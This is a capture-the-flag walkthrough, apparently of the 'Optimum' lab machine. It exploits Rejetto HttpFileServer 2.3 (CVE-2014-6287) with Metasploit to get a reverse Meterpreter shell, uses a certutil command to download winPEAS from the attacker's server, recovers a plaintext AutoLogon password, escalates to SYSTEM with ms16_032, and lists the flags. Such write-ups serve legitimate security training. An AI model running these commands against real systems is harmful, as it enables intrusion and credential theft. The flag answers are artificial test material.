>[!tldr] Optimum is a #easy #Windows machine which mainly focuses on enumeration of services with known exploits. Both exploits are easy to obtain and have associated Metasploit modules, making this machine fairly simple to complete.

# Guided Mode

## Task 1. `Which version of HttpFileServer is running on TCP port 80?`
1. I used `nmap` with `-sCV` to get the version
```shell
❯ nmap -sCV -p80 -Pn 10.129.110.87
<SNIP>
PORT   STATE SERVICE VERSION
80/tcp open  http    HttpFileServer httpd 2.3
|_http-title: HFS /
|_http-server-header: HFS 2.3
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```
- **Task 1:** `2.3`

## Task 2. `What is the 2014 CVE ID for a remote code execution vulnerability in the findMacroMarker function in HttpFileServer 2.3 version?`
1. I used `msfconsole`'s `search` to find more information
```shell
❯ msfconsole -q
msf > search HttpFileServer 2.3

Matching Modules
================

   #  Full Name                              Disclosure Date  Rank       Check  Name
   -  ---------                              ---------------  ----       -----  ----
   0  exploit/windows/http/rejetto_hfs_exec  2014-09-11       excellent  Yes    Rejetto HttpFileServer Remote Command Execution


Interact with a module by name or index. For example info 0, use 0 or use exploit/windows/http/rejetto_hfs_exec

msf > info 0

       Name: Rejetto HttpFileServer Remote Command Execution
     Module: exploit/windows/http/rejetto_hfs_exec
   Platform: Windows
       Arch:
 Privileged: No
    License: Metasploit Framework License (BSD)
       Rank: Excellent
  Disclosed: 2014-09-11
<SNIP>
References:
  https://nvd.nist.gov/vuln/detail/CVE-2014-6287
  OSVDB (111386)
  https://seclists.org/bugtraq/2014/Sep/85
  http://www.rejetto.com/wiki/index.php?title=HFS:_scripting_commands
```
- **Task 2:** `CVE-2014-6287`

## Task 3. `What user is the webserver running as? Provide the username without the domain.`
1. I used the msfconsole module `exploit/windows/http/rejetto_hfs_exec`
```shell
msf exploit(windows/http/rejetto_hfs_exec) > run
[*] Started reverse TCP handler on 10.10.14.108:4444
[*] Using URL: http://10.10.14.108:8080/p5sJ23
[*] Server started.
[*] Sending a malicious request to /
[*] Payload request received: /p5sJ23
[*] Sending stage (207036 bytes) to 10.129.110.87
[!] Tried to delete %TEMP%\yarWlLXO.vbs, unknown result
[*] Meterpreter session 1 opened (10.10.14.108:4444 -> 10.129.110.87:49162) at 2026-12-03 21:33:53 -0500
[*] Server stopped.

meterpreter > getuid
Server username: OPTIMUM\kostas
```

## User Flag
```shell
meterpreter > shell
Process 2752 created.
Channel 2 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Users\kostas\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is EE82-226D

 Directory of C:\Users\kostas\Desktop

10/12/2026  01:31 ��    <DIR>          .
10/12/2026  01:31 ��    <DIR>          ..
10/12/2026  01:31 ��    <DIR>          %TEMP%
18/03/2017  02:11 ��           760.320 hfs.exe
10/12/2026  01:26 ��                34 user.txt
               2 File(s)        760.354 bytes
               3 Dir(s)   5.668.401.152 bytes free

C:\Users\kostas\Desktop>type user.txt
type user.txt
892be43b43e6a9f1f103f103853cfc3d
```
- **User Flag:** `892be43b43e6a9f1f103f103853cfc3d`

## Task 5. `Optional question: What is the password for the kostas user?`
1. Lets get `winPEASx64.exe` onto the windows server!
2. First setup a upload server [[Python Upload Server - Quickstart]]
	1. `python -m venv .venv && source .venv/bin/activate.fish` -> python env
	2. `python3 -m http.server` -> Start server
3. I then entered a `temp` directory and downloaded from the server I setup
```shell
C:\Users\kostas\AppData\Local\Temp\rad3B340.tmp>certutil.exe -urlcache -split -f http://10.10.14.108:8000/winPEASx64.exe
```
4. Then i read through `winPeasex64` output and found
```shell
����������͹ Looking for AutoLogon credentials (T1552.002)
    Plaintext AutoLogon password found in Winlogon registry values
    AutoAdminLogon                :  1
    DefaultUserName               :  kostas
    DefaultPassword               :  kdeEjDowkS*
```
- **Task 5:** `kdeEjDowkS*`

## Task 6. `Which metasploit reconnaissance module can be used to list possible privilege escalation paths on a compromised system?`
1. Metasploit offers the recon module `local_exploit_suggester` to find exploits for the local machine you have a session in
## Root Flag
1. In order to get admin i ran `post/multi/recon/local_exploit_suggester`. I had to first background the previous shell/session then run this module
```shell
msf post(multi/recon/local_exploit_suggester) > run
[*] 10.129.110.87 - Collecting local exploits for x86/windows...
[*] 10.129.110.87 - 268 exploit checks are being tried...
<SNIP>
[*] Running check method for exploit 66 / 66
[*] 10.129.110.87 - Valid modules for session 1:
============================

#   Name                                                              Potentially Vulnerable?  Check Result
 -   ----                                                              -----------------------  ------------
 1   exploit/windows/local/bypassuac_comhijack                         Yes                      The target appears to be vulnerable. Windows Server 2012 R2 appears vulnerable
 2   exploit/windows/local/bypassuac_eventvwr                          Yes                      The target appears to be vulnerable. Version Windows Server 2012 R2 appears vulnerable
 3   exploit/windows/local/bypassuac_sluihijack                        Yes                      The target appears to be vulnerable. Version Windows Server 2012 R2 appears vulnerable
 4   exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move      Yes                      The service is running, but could not be validated. Vulnerable Windows 8.1/Windows Server 2012 R2 build detected!
 5   exploit/windows/local/ms16_032_secondary_logon_handle_privesc     Yes                      The service is running, but could not be validated. Windows session with multiple CPU cores detected
 6   exploit/windows/local/tokenmagic                                  Yes                      The target appears to be vulnerable. Version Windows Server 2012 R2 appears vulnerable
```
- It appears that `exploit/windows/local/ms16_032_secondary_logon_handle_privesc` is a success!

2. Next, we have to choose the correct session and read `root.txt`!
```shell
msf exploit(windows/local/ms16_032_secondary_logon_handle_privesc) > sessions -l

Active sessions
===============

  Id  Name  Type                     Information                    Connection
  --  ----  ----                     -----------                    ----------
  1         meterpreter x86/windows  OPTIMUM\kostas @ OPTIMUM       10.10.14.108:4444 -> 10.129.110.87:49180 (10.129.110.87)
  2         meterpreter x86/windows  OPTIMUM\kostas @ OPTIMUM       10.10.14.108:4444 -> 10.129.110.87:49175 (10.129.110.87)
  3         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ OPTIMUM  10.10.14.108:4444 -> 10.129.110.87:49184 (10.129.110.87)
  4         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ OPTIMUM  10.10.14.108:4444 -> 10.129.110.87:49190 (10.129.110.87)

msf exploit(windows/local/ms16_032_secondary_logon_handle_privesc) > sessions -i 3
[*] Starting interaction with 3...

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > shell
Process 1828 created.
Channel 1 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Windows\system32>cd ../../
cd ../../

C:\>cd Users
cd Users

C:\Users>type administrator\Desktop\root.txt
type administrator\Desktop\root.txt
10c4f6c3525796707d95219182763e1d
```
- **Root Flag:** `10c4f6c3525796707d95219182763e1d`

